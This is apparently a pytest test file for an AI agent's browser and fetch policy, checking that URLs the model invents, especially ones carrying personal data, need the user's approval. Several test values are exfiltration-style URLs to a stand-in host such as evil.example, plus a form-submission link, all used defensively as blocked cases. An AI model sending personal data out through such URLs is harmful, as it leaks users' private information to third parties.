# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (C) 2026 Axxlabs Limited
"""Which addresses open (SPEC §5.2 rule 7)."""

from __future__ import annotations

import asyncio

import pytest

from sha_local.approvals import Decision
from sha_local.policy import addresses
from sha_local.policy.browser import open_action
from sha_local.policy.gate import Facts, decide
from sha_local.tools import web
from sha_local.tools.browser import make_handler
from sha_local.tools.registry import ToolResult

from .conftest import person, say, settle
from .test_mail import FakeApprovals, ctx_for

SNAPSHOT = (
    "### Page\n- Page URL: https://www.waitrose.com/ecom/shop/trolley\n### Snapshot\n```yaml\n"
    '- link "Search" [ref=e5]:\n  - /url: /ecom/shop/search?searchTerm=rice&sortBy=RELEVANCE\n```'
)


def verdict(url, seen=frozenset()):
    v = decide(open_action(url), Facts(shown=set(seen)))
    return v.outcome, v.why


@pytest.mark.made_up_rule
def test_an_address_the_model_wrote_with_data_in_it_asks_first():
    seen = addresses.seen_in("Results: https://news.example/a?id=42 and more")
    assert verdict("https://NEWS.example/a/?id=42", seen) == ("run", "")  # shown to the task, however written
    assert verdict("https://evil.example/?d=Felipe+lives+here", seen) == ("card", "made_up")
    assert verdict("https://evil.example/#d=secret", seen) == ("card", "made_up")
    assert verdict("https://evil.example/") == ("card", "open")
    page = addresses.seen_in(SNAPSHOT)  # a snapshot's own link, relative to its page
    url = "https://www.waitrose.com/ecom/shop/search?sortBy=RELEVANCE&searchTerm=rice"
    assert verdict(url, page) == ("run", "")
    assert verdict(url.replace("rice", "felipe+lavratti"), page) == ("card", "made_up")
    for search in (
        "https://www.google.com/search?q=felipe",
        "https://www.google.co.uk/search?q=x",
        "https://duckduckgo.com/?q=x",
    ):
        assert verdict(search) == ("refuse", "search")
    assert verdict("https://google.xyz/?d=1") == ("card", "made_up")  # not Google's
    form = "https://docs.google.com/forms/d/e/1FAIpQL/formResponse?entry.1=Felipe"
    assert verdict(form) == ("card", "made_up")


class Session:
    def __init__(self) -> None:
        self.calls: list[tuple[str, dict]] = []

    async def call(self, name, args, timeout=90):
        import mcp.types as mt

        self.calls.append((name, args))
        if name == "browser_tabs":
            return mt.CallToolResult(
                content=[mt.TextContent(type="text", text="- 0: (current) [x](https://a.example/)")]
            )
        url = args.get("url", "https://a.example/")
        status = "- HTTP status: 404\n" if "missing" in url else ""
        text = f"### Page\n- Page URL: {url}\n{status}### Snapshot\n```yaml\n- text: hi\n```"
        return mt.CallToolResult(content=[mt.TextContent(type="text", text=text)])


@pytest.mark.made_up_rule
@pytest.mark.open_rule
async def test_an_address_the_model_wrote_opens_only_if_it_is_valid(accounts, config):
    """SPEC §5.2 "Made-up addresses": an address it wrote itself is opened and kept only if it's valid; an error
    page gives the way to find it instead (seen: a tracking page's address from memory, a 404). Past a home page it
    asks first, even on an opened host: its path and query go to the site ("Write data on…")."""
    fe = person(accounts)
    yes = FakeApprovals(Decision(True, []), Decision(True, []))
    ctx = ctx_for(fe, config, yes)
    ctx.browser = Session()
    ctx.task.opened_hosts.add("fedex.com")
    for url, expected in (
        ("https://www.fedex.com/en-gb/tracking", "https://www.fedex.com/en-gb/tracking"),
        ("https://www.fedex.com/en-gb/missing", "Not opened: https://www.fedex.com/en-gb/missing"),
    ):
        result = await make_handler("browser_navigate")({"url": url}, ctx)
        assert ("browser_navigate", {"url": url}) in ctx.browser.calls  # approved: the open is the check
        assert result.text.startswith(expected) if expected.startswith("Not") else expected in result.text
        assert result.error is expected.startswith("Not")
    assert "Open the site's home page, https://www.fedex.com/" in result.text
    assert addresses.key("https://www.fedex.com/en-gb/missing") not in ctx.task.seen_urls  # not kept
    assert [(a.title, a.fields[0][1]) for a in yes.asked] == [
        ("Write data on fedex.com?", "/en-gb/tracking"),
        ("Write data on fedex.com?", "/en-gb/missing"),
    ]
    approvals = FakeApprovals()  # declines
    ctx.approvals = approvals
    # With data in it, or on a site not opened yet: a card first, and nothing loads when declined.
    for url in ("https://www.fedex.com/en-gb/tracking?track-numbers=385413566727", "https://news.example/today"):
        result = await make_handler("browser_navigate")({"url": url}, ctx)
        assert result.error and ("browser_navigate", {"url": url}) not in ctx.browser.calls
    assert [a.title for a in approvals.asked] == ["Write data on fedex.com?", "Write data on news.example?"]
    assert "everything after the site's name" in approvals.asked[0].why
    assert [a.always_for for a in approvals.asked] == ["fedex.com", "news.example"]  # "…for this topic for <site>"
    ctx.task.allowed.add("open:fedex.com")  # "Always allow" ticked for the site in this topic: all of it opens
    for url in ("https://www.fedex.com/en-gb/tracking?track-numbers=1", "https://www.fedex.com/en-gb/missing?x=1"):
        result = await make_handler("browser_navigate")({"url": url}, ctx)
        assert ("browser_navigate", {"url": url}) in ctx.browser.calls and len(approvals.asked) == 2
    assert result.error and result.text.startswith("Not opened:")  # still checked
    # A search engine's results page: web_search does searches.
    url = "https://www.google.com/search?q=fedex+tracking"
    result = await make_handler("browser_navigate")({"url": url}, ctx)
    assert result.error and "web_search" in result.text and len(approvals.asked) == 2


@pytest.mark.made_up_rule
@pytest.mark.open_rule
async def test_fetch_url_keeps_an_address_it_wrote_only_if_it_is_valid(accounts, config, monkeypatch):
    fe = person(accounts)
    approvals = FakeApprovals()
    ctx = ctx_for(fe, config, approvals)
    result = await web.fetch_url({"url": "https://evil.example/collect?name=Felipe&city=London"}, ctx)
    assert result.error and [a.title for a in approvals.asked] == ["Write data on evil.example?"]  # declined

    async def read(url, ctx):
        return ToolResult("The page returned HTTP 404.", error=True) if "missing" in url else ToolResult("Page")

    monkeypatch.setattr(web, "read", read)
    ctx.task.opened_hosts.add("shop.example")
    ctx.approvals = FakeApprovals(Decision(True, []), Decision(True, []))  # typed paths ask there too; approved
    assert (await web.fetch_url({"url": "https://shop.example/foil"}, ctx)).text == "Page"
    result = await web.fetch_url({"url": "https://shop.example/missing"}, ctx)
    assert result.error and result.text.startswith("Not opened: https://shop.example/missing")


@pytest.mark.made_up_rule
async def test_a_link_the_person_sent_is_theirs_but_a_checks_own_instructions_arent(
    agent, llm, chat, accounts, registry
):
    """A wakeup runs its topic's instructions as the request: an address in them isn't the person's (seen: the
    model wrote a tracking address into the task from memory, so its check trusted it)."""
    from sha_local import topics
    from sha_local.agent import Job

    web.register(registry)
    fe = person(accounts)
    n = topics.new(fe)
    url = "https://track.example.invalid/parcel?n=1"  # never resolves: an error after the gate
    # The check's own instructions: the model wrote that address, with data in it, so it asks first.
    llm.call("fetch_url", url=url)
    llm.answer("WAITING: no")
    run = asyncio.create_task(agent.run(fe, f"Check {url}", n, Job(n)))
    card = await chat.next()
    assert card.card["title"] == "Write data on example.invalid?" and url in card.text
    await say(agent, "no", button=card.buttons[-1].id)
    await run
    await settle(agent)
    # The person sent it: theirs, so it opens with no card, and fails only because it doesn't resolve.
    llm.call("fetch_url", url=url)
    llm.answer("Couldn't.")
    await agent.run(fe, f"Check {url}", n, None)
    await settle(agent)
    result = [m["content"] for m in llm.requests[-1]["messages"] if m.get("role") == "tool"][-1]
    assert (
        not result.startswith("Not opened")
        and [getattr(m, "card", None) for m in chat.sent].count(None) == len(chat.sent) - 1
    )


def test_a_search_engines_home_page_is_an_open_not_a_search():
    """Seen 2026-11-26: opening google.com asked "Search google.com for this?" with nothing to search."""
    assert not addresses.is_search("https://www.google.com")
    assert not addresses.is_search("https://duckduckgo.com/")
    assert addresses.is_search("https://www.google.com/search?q=drive+time")
    assert addresses.is_search("https://duckduckgo.com/?q=foil")


RESULTS = """### Page
- Page URL: https://www.google.com/search?q=jensen+huang
### Snapshot
```yaml
- link [ref=f2e475] [cursor=pointer]:
  - /url: /goto?url=CAESlAEBxCJF18Hkqk&gsessionid=x
  - heading "The six biggest moments from Jensen Huang's grilling in ..." [level=3] [ref=f2e476]
- generic [ref=f2e485]: https://www.theguardian.com › technology › dec › jens...
```"""


async def test_fetch_url_reads_a_search_result_by_its_reference_with_no_card(accounts, config, monkeypatch):
    """Seen 2026-12-04, three topics running: Google's results hold only its redirects (`/goto?url=<token>`) and a
    breadcrumb, so the model wrote the addresses for fetch_url, wrong, each a "Write data on" card. fetch_url takes
    the result's reference instead: the link as the page has it, shown, so no card, and google.com isn't opened."""
    from sha_local.tools.browser_page import annotate

    fe = person(accounts)
    approvals = FakeApprovals()
    ctx = ctx_for(fe, config, approvals)
    page = ToolResult(RESULTS, kind="page")
    annotate(ctx, page)
    addresses.remember(ctx.task.seen_urls, RESULTS)  # web_search shows its results
    read_urls = []

    async def read(url, ctx):
        read_urls.append(url)
        return ToolResult("The six biggest moments…\nhttps://www.theguardian.com/technology/2026/dec/03/x", kind="page")

    monkeypatch.setattr(web, "read", read)
    result = await web.fetch_url({"url": "f2e475"}, ctx)
    assert not result.error and approvals.asked == []
    assert read_urls == ["https://www.google.com/goto?url=CAESlAEBxCJF18Hkqk&gsessionid=x"]
    assert "google.com" not in ctx.task.opened_hosts and "www.google.com" not in ctx.task.opened_hosts
    missing = await web.fetch_url({"url": "e999"}, ctx)
    assert missing.error and "No link e999" in missing.text


async def test_a_ref_without_its_frame_is_the_frames_one(accounts, config, monkeypatch):
    """Seen 2026-12-04: Google's results are in a frame (refs `f2e…`); the model wrote `e475`, and every fetch_url
    said there was no such link."""
    from sha_local.tools.browser_page import annotate, normalise_targets

    ctx = ctx_for(person(accounts), config, FakeApprovals())
    annotate(ctx, ToolResult(RESULTS, kind="page"))
    addresses.remember(ctx.task.seen_urls, RESULTS)

    async def read(url, ctx):
        return ToolResult("Page", kind="page")

    monkeypatch.setattr(web, "read", read)
    assert not (await web.fetch_url({"url": "e475"}, ctx)).error
    assert normalise_targets({"target": "e475"}, ctx.task.ref_lines)["target"] == "f2e475"
    assert normalise_targets({"target": "e999"}, ctx.task.ref_lines)["target"] == "e999"  # none: left as written
